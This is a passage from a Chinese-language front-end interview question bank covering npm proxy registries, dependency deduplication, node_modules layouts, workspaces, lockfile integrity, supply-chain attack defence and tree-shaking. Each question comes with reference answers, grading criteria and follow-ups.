- 类型声明生成与挂载（20%）
- files 白名单与发布前校验（15%）
- 依赖声明不 bundle（10%）

**常见错误**：
- 把 80 个函数打成一个 `index.js` 大 bundle，业务只用一个 `debounce` 也要引入整库，tree-shaking 完全失效。
- `exports` 只配了 ESM 入口，老的 webpack 4 或纯 CJS Node 项目 `require` 时直接报 `ERR_PACKAGE_PATH_NOT_EXPORTED`。
- 没配 `files` 字段，把 `src`、测试用例、CI 配置、README 截图全部发布到 registry，包体积翻十倍。

**延伸追问**：
- 如果候选人答对了，可追问：要不要给每个函数单独发子路径导出（`@company/utils/debounce`）？利弊是什么？
- 如果候选人答错了，可引导：`"type": "module"` 声明后，`.js` 后缀的 CJS 文件会被怎么解析？为什么 CJS 产物要用 `.cjs` 后缀？

**相关题目**：
- [FB-23-CO-A-015 tree-shaking 是什么？sideEffects 字段如何影响它](#FB-23-CO-A-015)
- [FB-23-CO-B-002 dependencies、devDependencies 与 peerDependencies 有什么区别](#FB-23-CO-B-002)

**参考资源**：
- [Node.js - Package entry points (exports)](https://nodejs.org/api/packages.html#package-entry-points)
- [publint](https://publint.dev/)

**口头回答版**：
> 产物出双格式：ESM 放 dist/esm，CJS 放 dist/cjs，用 exports 字段的条件入口分流，types 条件放最前面。源码一个函数一个文件，入口只做 re-export，不打成单文件 bundle，再配 sideEffects: false，tree-shaking 就能按函数粒度摇。类型用 tsc 单独生成 d.ts。运行时依赖走 dependencies 不打包，发布用 files 白名单只发 dist，发布前跑 publint 和 attw 校验各种解析模式下入口都能通。
---

<a id="FB-23-SD-B-001"></a>
### FB-23-SD-B-001：如何设计企业内部 npm 代理 Registry，实现跨项目依赖去重与统一缓存？

**题型**：系统设计题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：deduplication、包管理器选型
**出现频率**：高频
**预计回答时长**：3-5 分钟

**题目描述**：
某公司有 50+ 前端项目，都直接连接 npm registry，导致安装慢、重复下载、版本不一致。请设计一个企业内部 npm 代理 Registry，要求：
1. 支持全局缓存与跨项目依赖去重；
2. 支持安全扫描与黑名单/白名单策略；
3. 支持与现有 CI、pnpm/yarn/npm 工具链无缝集成。

**参考答案**：

核心设计：所有项目的安装流量收敛到一个企业代理 registry，代理层统一做缓存去重、安全扫描和准入控制，上游只回源官方 registry。

### 总体架构

```text
开发者 / CI
    │
    ▼
企业代理 Registry（Verdaccio / Nexus / Artifactory / cnpmcore）
    ├── 元数据缓存（packument，带 TTL）
    ├── tarball 缓存（按内容哈希去重，跨项目共享）
    ├── 扫描与准入（CVE / 许可证 / 安装脚本 / typosquatting）
    └── 权限与审计（scope 隔离、发布审批、访问日志）
    │
    ▼
上游 registry（registry.npmjs.org / 其他私有源）
```

### 缓存与跨项目去重

- tarball 按内容哈希（integrity）落盘，同一文件全公司只存一份；50+ 项目装同一个 lodash 只回源一次。
- 元数据缓存设合理 TTL：平衡"新版本可见性"与"上游压力"，热门票数据可主动预热。
- uplink 配置多个上游并设超时/失败转移（Verdaccio 的 `max_fails`、`fail_timeout`），上游抖动不影响安装。

### 安全与治理

- 白名单/黑名单：新包首次下载触发异步扫描，命中恶意特征进黑名单全公司阻断；高权限包（带 postinstall、访问网络/文件系统）入待审批队列。
- integrity 校验：缓存入库前校验 tarball 哈希与上游元数据一致，防止脏 tarball 长期驻留缓存污染所有下游。
- scope 隔离：内部包强制 `@company/*` scope，且代理配置该 scope 只解析内部源、绝不回源公共 registry——这是防 dependency confusion 的关键。
- 许可证：缓存层集成许可证识别，命中禁用清单（GPL/AGPL 等按企业策略）阻断下载并通知法务流程。

### 工具链集成

- 统一 `.npmrc`：所有项目 `registry=` 指向代理；CI 中校验 lockfile 里的 `resolved` 域名全部属于企业域名，发现直连公共源的 lockfile 拒绝合并。
- 认证：`//registry.company.com/:_authToken` 走 SSO/短期 token；本地与 CI 使用不同权限的账号（CI 只读 + 发布走专门流水线账号）。
- 高可用：存储用 S3/MinIO 共享后端，多实例 + 负载均衡；代理宕机时的降级策略（只读模式用缓存顶住，禁止回源穿透）。

### 选型建议

- 中小团队：Verdaccio，轻量、插件生态好、二开成本低。
- 大型企业多语言：Nexus / Artifactory，统一管理 npm/Docker/Maven，权限细。
- 超大规模或深度定制：基于 cnpmcore 自研，把扫描、审批、指标做成一等公民。


**评分维度**：
- 能画出代理 Registry 的整体架构（25%）
- 能说明 content-addressable 缓存与去重机制（25%）
- 能给出安全扫描、黑白名单、签名验证方案（25%）
- 能说明与 npmrc/CI/监控的集成方式（25%）

**常见错误**：

- 把代理 registry 只当缓存用，不在入库前做 integrity 校验：上游被污染一次，脏 tarball 在缓存里服务全公司几个月。
- 允许项目各自 `npm config set registry` 绕过代理：统一入口形同虚设，扫描和审计全部失效。
- 内部包不用独立 scope：同名公共包被抢注后，解析优先级配置不当时直接装到恶意包（dependency confusion）。
- 单节点部署无备份无降级预案，代理宕机当天全公司 CI 停摆。


**延伸追问**：
- 如果代理 Registry 宕机，CI 如何保证构建不中断？
- 如何处理上游 registry 删除了某个版本，但企业内部项目仍依赖它的情况？

**参考资源**：
- [Verdaccio](https://verdaccio.org/)
- [cnpmcore](https://github.com/cnpm/cnpmcore)
- [npm Docs - .npmrc](https://docs.npmjs.com/cli/v10/configuring-npm/npmrc)

**口头回答版**：
> 企业可以搭一个 npm 代理 Registry，比如 Verdaccio 或 Nexus。它向上游回源，本地按 content hash 缓存 tarball，实现跨项目去重。还要做安全扫描、黑白名单、许可证检查，内部发布的包要求签名或 provenance。所有项目的 .npmrc 统一指向代理，CI 里校验 resolved URL 都在企业域名下，并默认 ignore-scripts。

---

<a id="FB-23-CP-B-001"></a>

---

## 进阶题（11 道）{#advanced}

<a id="FB-23-CO-A-009"></a>
### FB-23-CO-A-009：包管理器的依赖解析算法与 deduplication 机制是怎样的？

**题型**：概念题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：依赖解析、deduplication、版本冲突、依赖树
**出现频率**：高频
**预计回答时长**：5-8 分钟

**题目描述**：
请描述包管理器如何解析依赖树、处理版本冲突，以及 deduplication（去重）策略。不同包管理器在去重上有什么差异？

**参考答案**：

依赖解析算法大致流程：

1. **构建依赖图**：从 `package.json` 出发，递归读取每个包的 `package.json`，收集所有依赖及其版本范围。
2. **版本求解（Version Solving）**：对每个依赖名，找出一个或多个版本满足所有约束。常用算法包括：
   - npm/yarn Classic：基于 SAT/回溯的约束求解，尽量在满足条件的前提下复用已安装版本。
   - yarn Berry：使用 optimized constraint solver，追求最小化重复。
   - pnpm：采用“严格依赖树”，只在子树内部求解，不随意提升。
3. **去重（deduplication）**：如果多个包都依赖同一版本的 `lodash`，包管理器会尽量只保留一份，通过 hoisting 或 hard link 复用。

不同管理器差异：

| 管理器 | 去重策略 | 特点 |
|--------|---------|------|
| npm | 扁平化 + lockfile | 尽量把兼容版本提升到顶层，可能引入幽灵依赖 |
| yarn Classic | 扁平化 + 缓存 | 类似 npm，安装更快，去重效果较好 |
| yarn Berry PnP | 全局 zip 缓存 | 所有项目共享缓存，天然去重 |
| pnpm | 全局 store + hard link | 同版本只存一份，项目内通过链接复用 |

版本冲突示例：

```text
app
├── A@1.0.0 -> lodash@^4.17.0
└── B@1.0.0 -> lodash@^4.17.21
```

如果 lodash 的最新 4.x 满足两者，通常只安装一份 `lodash@4.17.21`；如果 A 要求 `lodash@^3` 而 B 要求 `lodash@^4`，则会安装两个版本。

最佳实践：
- 定期检查 `npm ls {package}` 或 `pnpm why {package}` 查看重复版本。
- 使用 `resolutions`（yarn）或 `overrides`（npm/pnpm）强制统一版本。
- 在 Monorepo 中保持子包依赖版本一致，减少冲突。

**评分维度**：
- 能描述依赖树构建与版本求解过程（35%）
- 能解释 deduplication 与 hoisting 的关系（30%）
- 能对比不同包管理器的去重策略（25%）
- 能给出排查重复依赖的命令（10%）

**常见错误**：
- 认为 deduplication 就是删除重复文件，忽略版本兼容性约束。
- 认为所有包管理器都会把相同版本放到顶层。
- 不知道 `resolutions`/`overrides` 的存在。

**延伸追问**：
- 如果 A 和 B 依赖同一库的不同 major 版本，node_modules 会怎么组织？
- pnpm 的 `shamefully-hoist` 是做什么的？

**相关题目**：
- [FB-23-CO-B-007 幽灵依赖](#FB-23-CO-B-007)
- [FB-23-CO-P-019 依赖地狱与版本冲突](#FB-23-CO-P-019)

**参考资源**：
- [npm Docs - Dedupe](https://docs.npmjs.com/cli/v10/commands/npm-dedupe)
- [yarn - Constraint](https://yarnpkg.com/features/constraints)
- [pnpm - Dependency resolution](https://pnpm.io/how-peers-are-resolved)

**口头回答版**：
> 包管理器解析依赖时，会从 package.json 出发递归读取每个包的依赖，构建依赖图，然后做版本求解，尽量找出一个满足所有版本范围的版本。如果有多个包依赖同一个兼容版本，就会做 deduplication，只装一份。npm 和 yarn Classic 是通过扁平化 hoisting 到顶层来实现；pnpm 用全局 store 加硬链接，同版本只存一次；yarn Berry PnP 用全局 zip 缓存。如果两个包依赖同一个库的不同 major 版本，就会各自保留一份。

---

<a id="FB-23-CO-A-010"></a>
### FB-23-CO-A-010：npm、yarn Classic、yarn Berry PnP 与 pnpm 的 node_modules 结构有什么区别？

**题型**：概念题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：node_modules、包管理器、pnpm、yarn-pnp、结构对比
**出现频率**：高频
**预计回答时长**：5-8 分钟

**题目描述**：
请对比 npm、yarn Classic、yarn Berry PnP 与 pnpm 四种方案下 `node_modules` 的物理结构，分析它们对磁盘占用、幽灵依赖、构建兼容性的影响。

**参考答案**：

### npm（v5 以后）

采用**部分扁平化**结构：

```text
node_modules/
├── A/
├── B/
├── C/      <-- 被 A 依赖，也被提升上来
└── D/      <-- 被 B 依赖
```

- 尽量把兼容版本提升到顶层，减少重复。
- 子依赖仍可能嵌套在父包下（当版本冲突时）。
- 容易产生幽灵依赖。

### yarn Classic

与 npm 类似，也是**扁平化**结构，但通过全局缓存和并行安装提升速度。

```text
node_modules/
├── A/
├── B/
└── lodash/
    └── ...
```

### yarn Berry PnP

默认**没有传统 `node_modules`**：

```text
.pnp.cjs
.pnp.loader.mjs
.yarn/cache/
    ├── lodash-npm-4.17.21-...
    └── react-npm-18.2.0-...
```

- 依赖以 zip 形式存于 `.yarn/cache`。
- Node 通过 `.pnp.cjs` 中的映射表解析模块路径。
- 不存在幽灵依赖，但对部分工具链需要适配。

### pnpm

采用**严格依赖树 + 全局 store**：

```text
node_modules/
├── A -> .pnpm/A@1.0.0/node_modules/A
├── B -> .pnpm/B@1.0.0/node_modules/B
└── .pnpm/
    ├── A@1.0.0/node_modules/A
    │   └── C -> .pnpm/C@1.0.0/node_modules/C
    ├── B@1.0.0/node_modules/B
    │   └── C -> .pnpm/C@1.0.0/node_modules/C
    └── C@1.0.0/node_modules/C
```

- 顶层只有直接依赖的软链接。
- 真实文件存于 `.pnpm/{name}@{version}/node_modules/{name}`。
- 通过 hard link 指向全局 store，同版本只存一份。
- 间接依赖对顶层不可见，杜绝幽灵依赖。

对比总结：

| 维度 | npm | yarn Classic | yarn Berry PnP | pnpm |
|------|-----|--------------|----------------|------|
| 磁盘占用 | 大 | 较大 | 小 | 最小 |
| 幽灵依赖 | 易出现 | 易出现 | 无 | 无 |
| 兼容性 | 最好 | 好 | 需适配 | 较好 |
| Monorepo | 支持 | 支持 | 支持 | 优秀 |

最佳实践：
- 传统项目、IDE 兼容性要求高：npm / yarn Classic。
- 大型 Monorepo、磁盘敏感：pnpm。
- 想彻底消除 node_modules 复制：yarn Berry PnP。

**评分维度**：
- 能画出/说明四种 node_modules 结构（40%）
- 能分析对幽灵依赖的影响（25%）
- 能对比磁盘占用和兼容性（25%）
- 能给出选型建议（10%）

**常见错误**：
- 认为 pnpm 的 node_modules 和普通 npm 一样。
- 认为 yarn Berry PnP 完全不需要 node_modules，忽略 `.yarn` 目录。
- 不知道 pnpm 顶层只展示直接依赖。

**延伸追问**：
- 为什么 pnpm 能解决依赖分身（dependency duplication）问题？
- yarn Berry PnP 下如何调试 `require` 路径？

**相关题目**：
- [FB-23-CO-B-001 npm/yarn/pnpm 区别](#FB-23-CO-B-001)
- [FB-23-FS-P-017 pnpm store 原理](#FB-23-FS-P-017)

**参考资源**：
- [pnpm - How modules are resolved](https://pnpm.io/blog/2020/05/27/flat-node-modules-is-not-the-only-way)
- [Yarn - PnP Compatibility Table](https://yarnpkg.com/features/pnp#compatibility-table)

**口头回答版**：
> npm 和 yarn Classic 都是扁平化 node_modules，尽量把依赖提到顶层，容易产生幽灵依赖。yarn Berry PnP 默认没有 node_modules，依赖以 zip 形式存在 .yarn/cache，通过 .pnp.cjs 映射，没有幽灵依赖但部分工具要适配。pnpm 的 node_modules 顶层只有直接依赖的软链接，真实文件在 .pnpm 里，通过硬链接指向全局 store，同版本只存一份，既省磁盘又没有幽灵依赖。大型 Monorepo 我一般选 pnpm。

---

<a id="FB-23-EN-A-011"></a>
### FB-23-EN-A-011：Monorepo 中的 workspace 如何设计？包管理器 workspace 解决了什么问题？

**题型**：工程化题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：Monorepo、workspace、依赖管理、跨包引用
**出现频率**：高频
**预计回答时长**：5-8 分钟

**题目描述**：
请介绍 Monorepo 中 workspace 的概念、配置方式，以及它如何解决跨包依赖、版本统一和重复安装问题。

**参考答案**：

Workspace 允许在一个 Git 仓库中管理多个子包（package），共享一个 lockfile 和 node_modules，子包之间可以相互引用。

主流配置方式：

**npm workspace（v7+）**：

```json
{
  "workspaces": ["packages/*"]
}
```

```bash
npm install -w @scope/pkg-a lodash
npm run build -w @scope/pkg-a
```

**yarn workspace**：

```json
{
  "workspaces": ["packages/*"]
}
```

```bash
yarn workspace @scope/pkg-a add lodash
yarn workspaces run build
```

**pnpm workspace**：

```yaml
# pnpm-workspace.yaml
packages:
  - 'packages/*'
  - 'apps/*'
```

```bash
pnpm --filter @scope/pkg-a add lodash
pnpm -r run build
```

解决的问题：

1. **统一依赖版本**：所有子包共享 lockfile，避免各项目版本碎片化。
2. **跨包引用**：子包 A 可以通过 `dependencies` 引用子包 B，workspace 会创建软链接或本地映射。
3. **减少重复安装**：公共依赖只安装一份。
4. **原子化变更**：一次 PR 可修改多个相关包并统一发布。

workspace 协议示例（pnpm）：

```json
{
  "dependencies": {
    "@scope/utils": "workspace:*"
  }
}
```

发布时，`workspace:*` 会被替换为实际版本号。

最佳实践：
- 使用 `catalog:` 或统一版本管理策略减少子包版本漂移。
- 结合 Turborepo/Rush/Nx 做任务调度和缓存。
- 对私有包使用 `publishConfig` 控制发布行为。
- 开启 `strict-peer-dependencies=false` 或按需配置，避免 peer 冲突误报。

**评分维度**：
- 能说明 workspace 的核心价值（30%）
- 能写出 npm/yarn/pnpm 中至少一种配置（25%）
- 能解释跨包引用与统一版本机制（25%）
- 能提到与 Turborepo/Nx 等工具的配合（20%）

**常见错误**：
- 把 workspace 等同于简单的“多个项目放一起”。
- 子包版本各自为政，没有统一的 lockfile。
- 跨包引用时写死版本号，而不是用 `workspace:` 协议。

**延伸追问**：
- 在 workspace 中，如何优雅地管理公共依赖的版本？
- 如果子包 A 和子包 B 依赖不同版本的 lodash，workspace 会怎么处理？

**相关题目**：
- [FB-23-SC-R-026 从 0 设计 Monorepo 包管理方案](#FB-23-SC-R-026)
- [FB-23-CO-A-015 tree-shaking 与 sideEffects](#FB-23-CO-A-015)

**参考资源**：
- [pnpm - Workspaces](https://pnpm.io/workspaces)
- [npm Docs - workspaces](https://docs.npmjs.com/cli/v10/using-npm/workspaces)
- [Turborepo](https://turbo.build/repo)

**口头回答版**：
> Workspace 就是在一个仓库里管理多个子包，共享一个 lockfile 和 node_modules。配置方式各管理器不同，npm 和 yarn 是在 package.json 里写 workspaces 数组，pnpm 是单独建一个 pnpm-workspace.yaml。它能统一依赖版本、让子包之间相互引用、减少重复安装。比如 pnpm 里可以用 `workspace:*` 来引用本地子包，发布时会自动替换成真实版本。大型 Monorepo 还会配合 Turborepo 或 Nx 做任务调度和缓存。

---

<a id="FB-23-CO-A-012"></a>
### FB-23-CO-A-012：lockfile 安全与完整性校验是如何工作的？

**题型**：概念题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：lockfile、integrity、校验、subresource-integrity、安全
**出现频率**：中频
**预计回答时长**：5-8 分钟

**题目描述**：
请解释 lockfile 中的 `integrity` 字段是什么、如何生成、如何验证，以及它在防范供应链攻击中的作用。

**参考答案**：

`integrity` 字段是依赖 tarball 的 Subresource Integrity（SRI）哈希值，通常采用 `sha512-...` 格式。它用于校验下载的包在传输或存储过程中是否被篡改。

生成过程：

1. 包作者发布时，registry 计算 tarball 的 SHA-512 哈希。
2. 包管理器安装时把该哈希写入 lockfile。
3. 后续安装重新下载 tarball 后，计算本地哈希并与 lockfile 中的 `integrity` 比对，一致才写入 node_modules。

示例（package-lock.json）：

```json
{
  "node_modules/lodash": {
    "version": "4.17.21",
    "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
    "integrity": "sha512-v2kDEe57lecTulaDIuNTPy3Ry4gLGJ6Z1O3vE1krgXZNrsQ+LFTGHVxVjcXPs17LhbZVGedAJv8XZ1tvj5FvSg=="
  }
}
```

安全作用：

1. **防中间人攻击**：即使 registry 或 CDN 被劫持，只要哈希不匹配就会报错。
2. **防本地缓存污染**：缓存文件被篡改时会被检测出来。
3. **防 lockfile 投毒**：如果攻击者修改 lockfile 中的 resolved URL 指向恶意包，integrity 校验会失败。

注意事项：

- `resolved` 指向私有 registry 或镜像时，必须保证镜像也返回正确的 tarball。
- 使用 `--ignore-scripts` 安装后，仍需检查 integrity 是否匹配。
- npm 的 `npm audit signatures` 可验证包的发布签名。

校验失败的处理：

```bash
npm cache clean --force
rm -rf node_modules package-lock.json
npm install
```

最佳实践：
- 禁止手动修改 lockfile 中的 `integrity` 和 `resolved`。
- CI 中使用 `--frozen-lockfile`，发现不一致立即失败。
- 对内部私有包也要求 registry 提供 integrity。

**评分维度**：
- 能解释 integrity 的生成与校验流程（40%）
- 能说明 SRI 在供应链安全中的作用（30%）
- 能给出校验失败时的排查步骤（20%）
- 能提到 npm audit signatures（10%）

**常见错误**：
- 认为 integrity 只是版本号，和 semver 混淆。
- 认为 integrity 校验只发生在 npm publish 时。
- 手动修改 lockfile 后不知道如何恢复。

**延伸追问**：
- 如果 registry 返回的 tarball 哈希和 lockfile 不一致，可能是什么原因？
- npm 的 `audit signatures` 和 `integrity` 有什么区别？

**相关题目**：
- [FB-23-CO-B-004 什么是 lockfile](#FB-23-CO-B-004)
- [FB-23-SE-P-018 Sigstore 与 Provenance](#FB-23-SE-P-018)

**参考资源**：
- [W3C - Subresource Integrity](https://www.w3.org/TR/SRI/)
- [npm Docs - npm audit signatures](https://docs.npmjs.com/cli/v10/commands/npm-audit#audit-signatures)

**口头回答版**：
> lockfile 里的 integrity 是 tarball 的 sha512 哈希，用来校验下载的包有没有被篡改。安装时包管理器会重新算一遍哈希，和 lockfile 里的比对，不一致就报错。它能防中间人攻击、防缓存污染、防 lockfile 投毒。如果校验失败，可以先清缓存、删 node_modules 和 lockfile 再重装。npm 还有 audit signatures 可以验证发布签名，进一步加强安全。

---

<a id="FB-23-SE-A-013"></a>
### FB-23-SE-A-013：供应链攻击有哪些常见手段？如何防御 typosquatting 与恶意包？

**题型**：安全题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：supply-chain-security、typosquatting、恶意包、依赖安全
**出现频率**：高频
**预计回答时长**：5-8 分钟

**题目描述**：
请介绍前端供应链攻击的常见形式，重点说明 typosquatting（名称抢注）和恶意包的攻击原理，以及企业级防御措施。

**参考答案**：

常见供应链攻击形式：

1. **Typosquatting**：注册与流行包名称相近的包名，如 `lodash-es` 与 `loadash-es`，诱导开发者误装。
2. **Dependency confusion / Namespace confusion**：在公共 registry 注册与内部私有包同名的包，利用包管理器优先解析公共包的漏洞。
3. **Malicious package**：正常包被入侵，或在 `postinstall` 脚本中植入恶意代码。
4. **Compromised maintainer account**：维护者账号被盗，攻击者发布带后门的版本。
5. ** Protestware / Sabotage**：维护者故意在代码中加入破坏性逻辑表达抗议。

Typosquatting 防御：

- 使用私有 registry / scope，强制内部包必须使用 `@company/` scope。
- 在 CI 中校验包名拼写，使用 `npm typosquatting` 检测工具。
- 建立内部包白名单，禁止直接安装未审批包。
- 使用 lockfile 并启用 integrity 校验，避免被替换为恶意 tarball。

恶意包防御：

- **安装前**：
  - 审查包来源、作者、下载量、最近更新时间。
  - 使用 Snyk、Socket.dev、OpenSSF Scorecard 等工具做风险评估。
- **安装时**：
  - 默认 `--ignore-scripts`，CI 中禁止执行 `postinstall`。
  - 使用私有 registry 做代理和缓存，控制可安装包范围。
- **安装后**：
  - 运行 `npm audit` / `yarn npm audit` / `pnpm audit`。
  - 对 node_modules 做静态扫描，检测可疑网络调用、文件读写。
  - 限制生产环境运行时的网络/文件权限（如 seccomp、Docker 只读层）。

应急响应：

1. 发现恶意包后立即从 registry 和缓存中移除。
2. 回滚到已知安全版本。
3. 扫描构建产物和运行环境是否已被感染。
4. 复盘并加强审批流程。

**评分维度**：
- 能列举至少 4 种供应链攻击形式（30%）
- 能解释 typosquatting 和恶意包的原理（25%）
- 能从安装前/中/后三个层面给出防御措施（30%）
- 能提到应急响应流程（15%）

**常见错误**：
- 只关注运行时 XSS/CSRF，忽视依赖安装阶段的安全。
- 认为只有小厂会中招，忽略知名包被入侵的案例。
- 不在 CI 中禁用 `postinstall` 脚本。

**延伸追问**：
- 如果内部私有包名和公共包冲突，包管理器会优先装哪个？
- 你如何在团队里落地“依赖审批”流程？

**相关题目**：
- [FB-23-CO-B-008 npm audit](#FB-23-CO-B-008)
- [FB-23-SD-R-025 供应链安全防御体系](#FB-23-SD-R-025)

**参考资源**：
- [OWASP - Software Supply Chain Security](https://owasp.org/www-project-software-supply-chain-integrity/)
- [Snyk - Types of supply chain attacks](https://snyk.io/learn/software-supply-chain-security/)

**口头回答版**：
> 供应链攻击常见有几种：typosquatting 就是注册和知名包很像的名字骗你安装；dependency confusion 是在公共 registry 抢注内部私有包同名；恶意包是在 postinstall 脚本里植入后门；还有维护者账号被盗、protestware 故意破坏。防御上，安装前要审查来源、用 Snyk 等工具评分；安装时默认 --ignore-scripts，用私有 registry 控制范围；安装后跑 audit、做静态扫描。团队里还要建依赖审批和白名单机制。

---

<a id="FB-23-PE-A-014"></a>
### FB-23-PE-A-014：如何做包体积分析？有哪些常用工具和优化手段？

**题型**：性能优化题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：bundle-size、tree-shaking、性能优化、包体积
**出现频率**：高频
**预计回答时长**：5-8 分钟

**题目描述**：
请介绍前端项目分析依赖包体积的方法、常用工具，以及减小包体积的具体手段。

**参考答案**：

### 体积分析工具

1. **webpack-bundle-analyzer**：生成交互式 treemap，直观展示每个包占用。

```bash
npm install --save-dev webpack-bundle-analyzer
```

```js
const { BundleAnalyzerPlugin } = require('webpack-bundle-analyzer');
module.exports = {
  plugins: [new BundleAnalyzerPlugin()],
};
```

2. **rollup-plugin-visualizer**：Rollup/Vite 项目使用。

```bash
npm install --save-dev rollup-plugin-visualizer
```

```js
import { visualizer } from 'rollup-plugin-visualizer';
export default {
  plugins: [visualizer({ open: true })],
};
```

3. **source-map-explorer**：无需构建工具配置，直接分析 source map。

```bash
npx source-map-explorer dist/**/*.js
```

4. **Import Cost（VS Code 插件）**：实时显示每个 import 的大小。
5. **bundlephobia.com**：在线查询 npm 包体积和依赖树。

### 优化手段

1. **按需引入**：

```js
// 不推荐
import _ from 'lodash';

// 推荐
import debounce from 'lodash/debounce';
```

2. **Tree-shaking**：确保包支持 ESM，构建工具开启 tree-shaking，避免引入整个库。
3. **替换重型库**：如用 `dayjs` 替代 `moment`，用 `nanoid` 替代 `uuid`。
4. **代码分割**：

```js
const Chart = React.lazy(() => import('./Chart'));
```

5. **SideEffects 配置**：在 `package.json` 中正确声明 `sideEffects: false` 或具体文件列表。
6. **依赖去重**：统一版本，避免同一库多版本打包。
7. **移除未使用依赖**：使用 `depcheck` 扫描。

```bash
npx depcheck
```

最佳实践：
- 在 CI 中集成 `bundlesize` 或 `size-limit`，对关键产物设置体积阈值。
- 定期 review 体积报告，关注新增大依赖。
- 对 UI 组件库使用子路径导入或自动按需加载插件。

**评分维度**：
- 能列举至少 3 个体积分析工具（25%）
- 能说明 tree-shaking、sideEffects、代码分割等优化手段（40%）
- 能给出按需引入和替换库的示例（20%）
- 能提到 CI 体积门禁（15%）

**常见错误**：
- 只关注业务代码体积，忽视 node_modules 占比。
- 认为 tree-shaking 自动生效，没有检查库的 ESM 支持。
- 引入整个 lodash 却只用了几个函数。

**延伸追问**：
- 为什么有些库即使支持 ESM，tree-shaking 也不生效？
- 如何设置 CI 体积告警，防止包体积无限增长？

**相关题目**：
- [FB-23-CO-A-015 tree-shaking 与 sideEffects](#FB-23-CO-A-015)
- [FB-23-CP-R-028 大前端团队包管理标准化](#FB-23-CP-R-028)

**参考资源**：
- [webpack-bundle-analyzer](https://github.com/webpack-contrib/webpack-bundle-analyzer)
- [bundlephobia](https://bundlephobia.com/)
- [size-limit](https://github.com/ai/size-limit)

**口头回答版**：
> 分析包体积常用工具有 webpack-bundle-analyzer、rollup-plugin-visualizer、source-map-explorer，还有 bundlephobia 在线查。优化手段包括按需引入、tree-shaking、代码分割、替换重型库、正确配置 sideEffects、去重、删无用依赖。比如 lodash 不要整体 import，用哪个函数引哪个。CI 里可以接 bundlesize 或 size-limit，设置体积阈值，超过就阻断。

---

<a id="FB-23-CO-A-015"></a>
### FB-23-CO-A-015：`tree-shaking` 是什么？`sideEffects` 字段如何影响它？

**题型**：概念题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：tree-shaking、sideEffects、ESM、死代码消除
**出现频率**：高频
**预计回答时长**：5-8 分钟

**题目描述**：
请解释 `tree-shaking` 的原理，以及 `package.json` 中 `sideEffects` 字段对 tree-shaking 的影响。如何验证一个库是否支持 tree-shaking？

**参考答案**：

Tree-shaking 是构建工具通过**静态分析 ESM 的 import/export**，移除未被使用的代码，从而减小 bundle 体积。

实现前提：

1. 使用 ESM（`import` / `export`），而非 CommonJS（`require` / `module.exports`）。
2. 构建工具支持，如 Rollup、webpack（production mode）、Vite、esbuild。
3. 代码没有副作用，或副作用可被安全声明。

`sideEffects` 字段：

- 告诉构建工具哪些文件**有副作用**，不能随意删除。
- `false`：整个包都没有副作用，可以大胆删除未使用导出。
- 数组：列出有副作用的文件或 glob。

```json
{
  "sideEffects": false
}
```

```json
{
  "sideEffects": [
    "*.css",
    "*.less",
    "./src/polyfill.js"
  ]
}
```

如果 `sideEffects` 未声明或声明错误：

- 构建工具可能为安全起见保留所有代码，tree-shaking 失效。
- 也可能误删包含全局注册、样式注入、polyfill 的文件。

验证 tree-shaking 是否生效：

1. 使用 webpack-bundle-analyzer / rollup-plugin-visualizer 看产物。
2. 写一个最小复现：

```js
import { add } from 'my-lib';
console.log(add(1, 2));
```

如果产物中只包含 `add` 函数及相关依赖，说明生效。

最佳实践：
- 库作者发布 ESM 产物，并在 `package.json` 声明 `"module"` / `"exports"` / `"sideEffects"`。
- 避免在工具库顶层执行 `window.xx = ...` 等副作用代码。
- 样式文件通过 `sideEffects` 数组显式保留。

**评分维度**：
- 能解释 tree-shaking 基于 ESM 静态分析的原理（30%）
- 能说明 sideEffects 的 true/false/数组三种写法（30%）
- 能举例说明副作用文件应如何声明（20%）
- 能给出验证方法（20%）

**常见错误**：
- 认为 CommonJS 也能完美 tree-shaking。
- 把 `sideEffects` 写成 `sideEffect`（拼写错误）。
- 对包含全局样式/polyfill 的库错误声明 `sideEffects: false`。

**延伸追问**：
- webpack 的 `usedExports` 和 `sideEffects` 有什么区别？
- 一个库同时提供 CJS 和 ESM，构建工具会优先选哪个？

**相关题目**：
- [FB-23-PE-A-014 包体积分析](#FB-23-PE-A-014)
- [FB-23-CP-P-023 包管理器选型](#FB-23-CP-P-023)

**参考资源**：
- [webpack - Tree Shaking](https://webpack.js.org/guides/tree-shaking/)
- [Rollup - Tree-shaking](https://rollupjs.org/tutorial/#tree-shaking)

**口头回答版**：
> tree-shaking 就是构建工具通过静态分析 ESM 的 import/export，把没用到的代码删掉。前提是要用 ESM，代码最好没有副作用。package.json 里的 sideEffects 字段告诉构建工具哪些文件有副作用不能删。写 false 表示整个包都没副作用；写数组表示哪些文件有副作用，比如 CSS、polyfill。库作者要正确声明 sideEffects，不然要么摇不掉，要么把该保留的也删了。可以用 webpack-bundle-analyzer 验证。

---

<a id="FB-23-EN-A-016"></a>
### FB-23-EN-A-016：CI 中的依赖缓存策略如何设计？lockfile 在其中起什么作用？

**题型**：工程化题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：cicd、cache、lockfile、CI 缓存、安装加速
**出现频率**：中频
**预计回答时长**：5-8 分钟

**题目描述**：
请设计一个前端 CI pipeline 中的依赖缓存策略，说明 lockfile 如何作为缓存 key，以及如何处理缓存失效和安全更新。

**参考答案**：

### 缓存策略设计

核心思路：把包管理器缓存目录（tarball/解压产物）作为 CI cache，key 由 lockfile 哈希决定，lockfile 不变则缓存复用。

**GitHub Actions 示例（pnpm）**：

```yaml
jobs:
  build:
    steps:
      - uses: actions/checkout@v4

      - uses: pnpm/action-setup@v2
        with:
          version: 8

      - uses: actions/setup-node@v4
        with:
          node-version: 20
          cache: 'pnpm'

